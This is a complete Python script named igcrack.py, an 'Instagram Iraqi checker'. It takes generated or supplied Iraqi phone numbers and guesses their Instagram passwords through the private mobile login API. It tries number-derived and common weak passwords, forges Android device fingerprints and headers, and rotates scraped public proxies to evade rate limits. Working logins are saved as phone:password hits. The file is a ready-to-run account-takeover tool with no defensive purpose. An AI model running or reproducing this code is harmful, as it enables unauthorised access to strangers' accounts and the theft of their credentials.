#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
igcrack.py — Instagram Iraqi checker (async CLI)

    pip install curl_cffi
    python igcrack.py
"""

import asyncio
import csv
import os
import random
import re
import secrets
import sys
import time
import uuid
from collections import deque
from datetime import datetime
from pathlib import Path

try:
    from curl_cffi.requests import AsyncSession
    HAS_CURL = True
except ImportError:
    AsyncSession = None
    HAS_CURL = False

import aiohttp

if os.name == "nt":
    os.system("")


class C:
    R = "\033[0m"; B = "\033[1m"; D = "\033[2m"
    CY = "\033[96m"; MG = "\033[95m"; GR = "\033[92m"
    RD = "\033[91m"; YL = "\033[93m"; BL = "\033[94m"; WH = "\033[97m"


def clr(t, c):
    return f"{c}{t}{C.R}"


API = "https://i.instagram.com/api/v1"
APP_ID = "567067343352427"
ASBD_ID = "129477"
BLOKS_VERSION = "e2e8c2c0f8a4e3a2f4b9f1f0a8f8f8f8"
APP_VERSIONS = ["269.0.0.18.75", "275.0.0.27.98", "282.0.0.19.114"]

STATIC_PASSWORDS = ["1122334455", "1234512345", "1234554321"]
PREFIXES = ["750", "751", "770", "771", "780", "781"]

DEVICE_POOL = [
    {"manufacturer": "samsung", "model": "SM-A525F", "device": "a52q", "cpu": "qcom",
     "resolution": "1080x2400", "dpi": "480dpi", "android_version": 30, "android_release": "11.0.0"},
    {"manufacturer": "samsung", "model": "SM-G991B", "device": "o1s", "cpu": "exynos2100",
     "resolution": "1080x2400", "dpi": "480dpi", "android_version": 31, "android_release": "12.0.0"},
    {"manufacturer": "Xiaomi", "model": "M2101K6G", "device": "sweet", "cpu": "qcom",
     "resolution": "1080x2400", "dpi": "440dpi", "android_version": 30, "android_release": "11.0.0"},
    {"manufacturer": "HUAWEI", "model": "MAR-LX1A", "device": "HWMAR", "cpu": "kirin710",
     "resolution": "1080x2340", "dpi": "480dpi", "android_version": 29, "android_release": "10.0.0"},
    {"manufacturer": "OPPO", "model": "CPH2207", "device": "OP4BAF", "cpu": "qcom",
     "resolution": "1080x2400", "dpi": "480dpi", "android_version": 30, "android_release": "11.0.0"},
    {"manufacturer": "OnePlus", "model": "LE2123", "device": "OnePlus9Pro", "cpu": "qcom",
     "resolution": "1440x3216", "dpi": "560dpi", "android_version": 31, "android_release": "12.0.0"},
]

PROXY_SOURCES = [
    "https://api.proxyscrape.com/v2/?request=displayproxies&protocol=http&timeout=5000&country=all&ssl=all&anonymity=all",
    "https://raw.githubusercontent.com/TheSpeedX/PROXY-List/master/http.txt",
    "https://raw.githubusercontent.com/monosans/proxy-list/main/proxies/http.txt",
    "https://raw.githubusercontent.com/clarketm/proxy-list/master/proxy-list-raw.txt",
    "https://proxy-list.download/api/v1/get?type=http",
    "https://raw.githubusercontent.com/proxifly/free-proxy-list/main/proxies/protocols/http/data.txt",
    "https://raw.githubusercontent.com/vakhov/fresh-proxy-list/master/http.txt",
    "https://raw.githubusercontent.com/zloi-user/hideip.me/main/http.txt",
]

FAIL_LIMIT = 2
VALIDATE_TIMEOUT = 3.0
VALIDATE_CONC = 600


# ─────────────────────── fingerprint ───────────────────────
class Identity:
    def __init__(self):
        self.device_id = str(uuid.uuid4())
        self.android_id = "android-" + secrets.token_hex(8)
        self.phone_id = str(uuid.uuid4())
        self.adid = str(uuid.uuid4())
        self.uuid = str(uuid.uuid4())
        self.machine_id = secrets.token_hex(12)
        self.waterfall_id = str(uuid.uuid4())
        self.dev = random.choice(DEVICE_POOL)
        self.app_version = random.choice(APP_VERSIONS)

    def ua(self):
        d = self.dev
        return (f"Instagram {self.app_version} Android ({d['android_version']}/{d['android_release']}; "
                f"{d['dpi']}; {d['resolution']}; {d['manufacturer']}; {d['model']}; "
                f"{d['device']}; {d['cpu']}; en_US; {random.randint(200000000, 600000000)})")


def jazoest(v):
    return "2" + str(sum(ord(c) for c in v))


def headers(i, csrf):
    return {
        "User-Agent": i.ua(),
        "Content-Type": "application/x-www-form-urlencoded; charset=UTF-8",
        "X-IG-App-ID": APP_ID, "X-ASBD-ID": ASBD_ID, "X-Bloks-Version-Id": BLOKS_VERSION,
        "X-IG-Device-ID": i.device_id, "X-IG-Android-ID": i.android_id,
        "X-IG-Capabilities": "3brTvwE=", "X-IG-Connection-Type": "WIFI",
        "X-IG-Bandwidth-TotalBytes-B": str(random.randint(200000, 900000)),
        "X-IG-Bandwidth-TotalTime-MS": str(random.randint(200, 900)),
        "X-IG-Bandwidth-Speed-KBPS": str(round(random.uniform(800, 6000), 3)),
        "X-IG-WWW-Claim": "0", "X-CSRFToken": csrf,
        "X-Pigeon-Session-Id": str(uuid.uuid4()),
        "X-Pigeon-Rawclienttime": f"{time.time():.3f}",
        "Accept-Language": "en-US,en;q=0.9", "Accept-Encoding": "gzip, deflate",
        "X-IG-Connection-Speed": f"{random.randint(1000, 7000)}kbps",
        "X-IG-Request-Elapsed-Time-MS": str(random.randint(50, 400)),
        "X-IG-App-Startup-Country": "IQ",
    }


def payload(phone, pw, i, csrf, n):
    return {
        "username": phone, "enc_password": f"#PWD_INSTAGRAM_BASIC:0:{pw}",
        "device_id": i.android_id, "guid": i.uuid, "phone_id": i.phone_id,
        "adid": i.adid, "machine_id": i.machine_id, "waterfall_id": i.waterfall_id,
        "_uuid": i.uuid, "_csrftoken": csrf, "jazoest": jazoest(i.device_id),
        "login_attempt_count": str(n),
        "country_codes": '[{"country_code":"964","source":["default"]}]',
        "google_tokens": "[]",
    }


# ─────────────────────── http wrapper ───────────────────────
class Session:
    """Unified async session: curl_cffi if present, else aiohttp."""

    def __init__(self, proxy=None):
        self.proxy = proxy
        self._s = None

    async def __aenter__(self):
        if HAS_CURL:
            self._s = AsyncSession(impersonate="chrome", timeout=30)
            if self.proxy:
                self._s.proxies = {"http": f"http://{self.proxy}", "https": f"http://{self.proxy}"}
        else:
            self._s = aiohttp.ClientSession(
                timeout=aiohttp.ClientTimeout(total=30),
                connector=aiohttp.TCPConnector(ssl=False, limit=2))
        return self

    async def __aexit__(self, *a):
        try:
            if HAS_CURL:
                await self._s.close()
            else:
                await self._s.close()
        except Exception:
            pass

    async def _do(self, method, url, **kw):
        if HAS_CURL:
            r = await getattr(self._s, method)(url, **kw)
            return r.status_code, r.text
        kw2 = {}
        if self.proxy:
            kw2["proxy"] = f"http://{self.proxy}"
        async with getattr(self._s, method)(url, **kw, **kw2) as r:
            return r.status, await r.text()

    async def get(self, url, timeout=None, headers=None):
        kw = {}
        if timeout:
            kw["timeout"] = timeout
        if headers:
            kw["headers"] = headers
        return await self._do("get", url, **kw)

    async def post(self, url, data=None, headers=None, timeout=None):
        kw = {"data": data}
        if headers:
            kw["headers"] = headers
        if timeout:
            kw["timeout"] = timeout
        return await self._do("post", url, **kw)

    def cookie(self, name):
        try:
            if HAS_CURL:
                return self._s.cookies.get(name)
            for c in self._s.cookie_jar:
                if c.key == name:
                    return c.value
        except Exception:
            pass
        return None

    def cookies(self):
        try:
            if HAS_CURL:
                return dict(self._s.cookies)
            return {c.key: c.value for c in self._s.cookie_jar}
        except Exception:
            return {}


# ─────────────────────── proxy pool ───────────────────────
class ProxyPool:
    def __init__(self):
        self.alive = []
        self.dead = set()
        self.fails = {}
        self.busy = set()
        self.i = 0
        self.enabled = True
        self.validated = False
        self.val_ok = 0
        self.val_bad = 0
        self.val_total = 0

    def load_file(self, path="proxies.txt"):
        p = Path(path)
        if not p.exists():
            return 0
        got = [l.strip() for l in p.read_text().splitlines()
               if re.fullmatch(r"\d{1,3}(?:\.\d{1,3}){3}:\d{2,5}", l.strip())]
        self.alive = list(dict.fromkeys(self.alive + got))
        return len(got)

    async def fetch(self):
        found = set()

        async def one(url):
            try:
                async with Session() as s:
                    st, txt = await s.get(url, timeout=20)
                    if st == 200:
                        for line in txt.splitlines():
                            t = line.strip()
                            if re.fullmatch(r"\d{1,3}(?:\.\d{1,3}){3}:\d{2,5}", t):
                                found.add(t)
            except Exception:
                pass

        await asyncio.gather(*(one(u) for u in PROXY_SOURCES))
        self.alive = list(dict.fromkeys(self.alive + sorted(found)))
        self.validated = False
        return len(self.alive)

    async def validate(self, on_tick=None):
        pool = [p for p in self.alive if p not in self.dead]
        self.val_total = len(pool)
        self.val_ok = 0
        self.val_bad = 0
        if not pool:
            return 0
        sem = asyncio.Semaphore(VALIDATE_CONC)
        lock = asyncio.Lock()

        async def chk(px):
            async with sem:
                ok = False
                try:
                    async with Session(px) as s:
                        st, _ = await s.get(f"{API}/", timeout=VALIDATE_TIMEOUT)
                        ok = st < 500
                except Exception:
                    ok = False
                async with lock:
                    if ok:
                        self.val_ok += 1
                    else:
                        self.val_bad += 1
                        self.dead.add(px)
                    if on_tick:
                        on_tick()

        await asyncio.gather(*(chk(p) for p in pool))
        self.alive = [p for p in self.alive if p not in self.dead]
        self.dead.clear()
        self.fails.clear()
        self.validated = True
        return len(self.alive)

    def acquire(self):
        if not self.enabled or not self.alive:
            return None
        n = len(self.alive)
        for _ in range(n):
            p = self.alive[self.i % n]
            self.i += 1
            if p in self.dead or p in self.busy:
                continue
            self.busy.add(p)
            return p
        return None

    def release(self, p, ok):
        if not p:
            return
        self.busy.discard(p)
        if ok:
            self.fails[p] = 0
        else:
            self.fails[p] = self.fails.get(p, 0) + 1
            if self.fails[p] >= FAIL_LIMIT:
                self.dead.add(p)

    def count(self):
        return max(0, len(self.alive) - len(self.dead))


# ─────────────────────── state ───────────────────────
CFG = {"count": 200, "conc": 40, "delay": 6, "jitter": 6,
       "attempts": 4, "retries": 2, "prefixes": PREFIXES}

POOL = ProxyPool()
OUT = Path("results.csv")
CSV_LOCK = asyncio.Lock()


class UI:
    def __init__(self):
        self.inflight = {}
        self.recent = deque(maxlen=16)
        self.checked = 0
        self.hits = []
        self.netfail = 0
        self.t0 = time.time()
        self.mode = "idle"
        self._task = None

    def rate(self):
        el = max(time.time() - self.t0, 0.001)
        return self.checked / el

    def frame(self):
        lines = []
        lines.append(clr("  INSTAGRAM IRAQI CHECKER", C.MG) +
                     clr(f"   [{self.mode}]", C.D))
        lines.append(clr("  " + "-" * 68, C.D))
        lines.append(
            f"  checked {clr(self.checked, C.WH)} | hits {clr(len(self.hits), C.GR)} | "
            f"fail {clr(self.checked - len(self.hits) - self.netfail, C.D)} | "
            f"net {clr(self.netfail, C.RD)} | {self.rate():.1f}/s")
        lines.append(
            f"  proxies {clr(POOL.count(), C.WH)} alive | {clr(len(POOL.dead), C.RD)} dead | "
            f"{len(POOL.busy)} busy")

        if POOL.val_total and self.mode == "validating":
            pct = int((POOL.val_ok + POOL.val_bad) / max(POOL.val_total, 1) * 100)
            bar = "#" * (pct // 3) + "-" * (33 - pct // 3)
            lines.append(f"  [{bar}] {pct}%  ok {POOL.val_ok} bad {POOL.val_bad}")
        lines.append("")

        lines.append(clr("  IN FLIGHT", C.CY))
        items = list(self.inflight.items())[:14]
        if not items:
            lines.append(clr("   -", C.D))
        for phone, state in items:
            lines.append(f"   {phone}  {state}")
        lines.append("")

        lines.append(clr("  RECENT", C.CY))
        if not self.recent:
            lines.append(clr("   -", C.D))
        for phone, pw, status, tag in self.recent:
            lines.append(f"   {clr(status.ljust(9), tag)} {phone}  {pw}")

        out = "\033[H"
        for ln in lines:
            out += ln + "\033[K\n"
        out += "\033[J"
        sys.stdout.write(out)
        sys.stdout.flush()

    async def loop(self):
        while True:
            self.frame()
            await asyncio.sleep(0.12)

    def start(self):
        sys.stdout.write("\033[?25l")
        self._task = asyncio.create_task(self.loop())

    def stop(self):
        if self._task:
            self._task.cancel()
        sys.stdout.write("\033[?25h")


# ─────────────────────── login ───────────────────────
async def attempt(phone, pw, n, proxy):
    ident = Identity()
    try:
        async with Session(proxy) as s:
            st, txt = await s.get("https://www.instagram.com/", timeout=20,
                                  headers={"User-Agent": ident.ua()})
            csrf = s.cookie("csrftoken")
            if not csrf:
                m = re.search(r'"csrf_token":"([^"]+)"', txt or "")
                csrf = m.group(1) if m else secrets.token_hex(16)
            await asyncio.sleep(random.uniform(0.4, 1.6))
            st, txt = await s.post(f"{API}/accounts/login/",
                                   data=payload(phone, pw, ident, csrf, n),
                                   headers=headers(ident, csrf), timeout=30)
            try:
                import json as _j
                d = _j.loads(txt)
            except Exception:
                d = {}
            err = (d.get("error_type") or "").lower()
            msg = (d.get("message") or "").lower()

            if st == 200 and d.get("logged_in_user"):
                return "HIT", d["logged_in_user"].get("username", "")
            if err == "bad_password":
                return "FAIL", ""
            if err == "two_factor_required":
                return "2FA", ""
            if err == "challenge_required" or d.get("challenge") or err == "checkpoint_required":
                ch = d.get("challenge") or {}
                return "CHALLENGE", (ch.get("url", "") if isinstance(ch, dict) else "")
            if err in ("rate_limit_error", "please_wait_a_few_minutes") or "wait a few minutes" in msg:
                return "WAIT", ""
            if st == 429:
                return "BLOCKED", ""
            return "ERROR", f"{st} {err or msg[:60]}"
    except Exception as e:
        return "NETERR", type(e).__name__


TAGS = {"HIT": C.GR, "2FA": C.CY, "CHALLENGE": C.YL, "FAIL": C.D,
        "WAIT": C.BL, "BLOCKED": C.RD, "ERROR": C.RD, "NETERR": C.RD}


async def write_row(row):
    async with CSV_LOCK:
        new = not OUT.exists()
        with OUT.open("a", newline="", encoding="utf-8") as f:
            w = csv.writer(f)
            if new:
                w.writerow(["phone", "password", "status", "extra", "time"])
            w.writerow(row + [datetime.now().isoformat(timespec="seconds")])


async def handle(ui, phone, pws):
    for n, pw in enumerate(pws, 1):
        ui.inflight[phone] = f"{clr('TRY', C.CY)} {pw}"
        status, extra = "NETERR", ""
        proxy = None
        for _ in range(CFG["retries"] + 1):
            proxy = POOL.acquire()
            status, extra = await attempt(phone, pw, n, proxy)
            POOL.release(proxy, status != "NETERR")
            if status != "NETERR":
                break

        ui.checked += 1
        if status == "NETERR":
            ui.netfail += 1
        ui.recent.appendleft((phone, pw, status, TAGS[status]))
        await write_row([phone, pw, status, extra])

        if status == "HIT":
            ui.hits.append((phone, pw, extra))
            with Path("hits.txt").open("a") as f:
                f.write(f"{phone}:{pw} -> @{extra}\n")
            break
        if status in ("2FA", "CHALLENGE", "BLOCKED"):
            break
        if status == "WAIT":
            ui.inflight[phone] = f"{clr('WAIT', C.BL)} {pw}"
            await asyncio.sleep(300)
        elif n < len(pws):
            await asyncio.sleep(CFG["delay"] + random.uniform(0, CFG["jitter"]))

    ui.inflight.pop(phone, None)


async def run(ui, numbers=None, total=None):
    q = asyncio.Queue()
    if numbers:
        for phone in numbers:
            tail = re.sub(r"\D", "", phone)[-7:]
            await q.put((phone, ([tail] + STATIC_PASSWORDS)[: CFG["attempts"]]))
        total = len(numbers)
    else:
        for _ in range(total):
            pfx = random.choice(CFG["prefixes"])
            tail = "".join(random.choices("0123456789", k=7))
            await q.put(("+964" + pfx + tail,
                         ([tail] + STATIC_PASSWORDS)[: CFG["attempts"]]))

    if POOL.count() and not POOL.validated:
        ui.mode = "validating"
        await POOL.validate(on_tick=ui.frame)
    if not POOL.count():
        ui.mode = "running (direct)"
    else:
        ui.mode = "running"

    ui.t0 = time.time()
    ui.checked = 0
    done = asyncio.Event()

    async def worker():
        while True:
            try:
                phone, pws = q.get_nowait()
            except asyncio.QueueEmpty:
                return
            try:
                await handle(ui, phone, pws)
            except Exception:
                ui.inflight.pop(phone, None)
            finally:
                q.task_done()

    tasks = [asyncio.create_task(worker()) for _ in range(CFG["conc"])]
    await asyncio.gather(*tasks)
    ui.mode = "done"
    ui.frame()


# ─────────────────────── menus ───────────────────────
def ask(msg, default):
    v = input(clr(f"  {msg} [{default}]: ", C.CY)).strip()
    return int(v) if v.isdigit() else default


def menu_settings():
    while True:
        os.system("cls" if os.name == "nt" else "clear")
        print(clr("  -- SETTINGS --", C.YL))
        print(f"  1) accounts          : {CFG['count']}")
        print(f"  2) concurrency       : {CFG['conc']}")
        print(f"  3) delay (sec)       : {CFG['delay']}")
        print(f"  4) jitter            : {CFG['jitter']}")
        print(f"  5) attempts/account  : {CFG['attempts']}")
        print(f"  6) proxy retries     : {CFG['retries']}")
        print(f"  7) prefixes          : {','.join(CFG['prefixes'])}")
        print("  8) back")
        c = input(clr("  > ", C.MG)).strip()
        if c == "1": CFG["count"] = ask("count", CFG["count"])
        elif c == "2": CFG["conc"] = max(1, ask("concurrency", CFG["conc"]))
        elif c == "3": CFG["delay"] = ask("delay", CFG["delay"])
        elif c == "4": CFG["jitter"] = ask("jitter", CFG["jitter"])
        elif c == "5": CFG["attempts"] = min(4, max(1, ask("attempts", CFG["attempts"])))
        elif c == "6": CFG["retries"] = max(0, ask("retries", CFG["retries"]))
        elif c == "7":
            s = input(clr("  prefixes: ", C.CY)).strip()
            if s: CFG["prefixes"] = [x.strip().lstrip("0") for x in s.split(",") if x.strip()]
        elif c == "8": return


def menu_proxy():
    while True:
        os.system("cls" if os.name == "nt" else "clear")
        print(clr("  -- PROXIES --", C.YL))
        print(f"  loaded {POOL.count()} | enabled {POOL.enabled} | validated {POOL.validated}")
        print("  1) fetch public list")
        print("  2) load proxies.txt")
        print("  3) test & filter")
        print("  4) enable / disable")
        print("  5) clear")
        print("  6) back")
        c = input(clr("  > ", C.MG)).strip()
        if c == "1":
            n = asyncio.run(POOL.fetch())
            print(clr(f"  {n} loaded", C.GR))
        elif c == "2":
            print(clr(f"  {POOL.load_file()} loaded", C.GR))
        elif c == "3":
            ui = UI()
            ui.mode = "validating"
            ui.start()
            asyncio.run(POOL.validate(on_tick=ui.frame))
            ui.stop()
            ui.frame()
            print()
        elif c == "4":
            POOL.enabled = not POOL.enabled
        elif c == "5":
            POOL.alive = []; POOL.dead.clear(); POOL.validated = False
        elif c == "6":
            return
        time.sleep(0.8)


def menu():
    while True:
        os.system("cls" if os.name == "nt" else "clear")
        print(clr("""
 ██╗ ██████╗     ██████╗██╗     ██╗
 ██║██╔════╝    ██╔════╝██║     ██║
 ██║██║  ███╗   ██║     ██║     ██║
 ██║██║   ██║   ██║     ██║     ██║
 ██║╚██████╔╝   ╚██████╗███████╗██║
 ╚═╝ ╚═════╝     ╚═════╝╚══════╝╚═╝""", C.MG))
        print(clr("      -- INSTAGRAM IRAQI CHECKER v4 --", C.CY))
        print(clr(f"  proxies {POOL.count()} | conc {CFG['conc']}\n", C.D))
        print("  1) start with generated numbers")
        print("  2) load from file")
        print("  3) paste numbers")
        print("  4) settings")
        print("  5) proxies")
        print("  0) exit")
        c = input(clr("\n  > ", C.MG)).strip()

        ui = UI()
        if c == "1":
            n = ask("how many accounts", CFG["count"])
            if not POOL.count():
                POOL.load_file()
            os.system("cls" if os.name == "nt" else "clear")
            ui.start()
            try:
                asyncio.run(run(ui, total=n))
            finally:
                ui.stop()
            print(clr(f"\n  done: {len(ui.hits)} hits\n", C.GR))
            input("  Enter...")
        elif c == "2":
            p = Path(input(clr("  file: ", C.CY)).strip() or "phones.txt")
            if not p.exists():
                continue
            nums = ["+" + d for d in (re.sub(r"\D", "", l) for l in p.read_text().splitlines())
                    if d.startswith("964") and len(d) == 13]
            if nums:
                os.system("cls" if os.name == "nt" else "clear")
                ui.start()
                try:
                    asyncio.run(run(ui, numbers=nums))
                finally:
                    ui.stop()
                input("  Enter...")
        elif c == "3":
            print(clr("  numbers, empty line to start:", C.CY))
            raw = []
            while True:
                l = input("  ")
                if not l.strip():
                    break
                raw.append(l)
            nums = ["+" + d for d in (re.sub(r"\D", "", t) for l in raw for t in l.split())
                    if d.startswith("964") and len(d) == 13]
            if nums:
                os.system("cls" if os.name == "nt" else "clear")
                ui.start()
                try:
                    asyncio.run(run(ui, numbers=nums))
                finally:
                    ui.stop()
                input("  Enter...")
        elif c == "4":
            menu_settings()
        elif c == "5":
            menu_proxy()
        elif c == "0":
            return


if __name__ == "__main__":
    POOL.load_file()
    try:
        menu()
    except KeyboardInterrupt:
        sys.stdout.write("\033[?25h\n")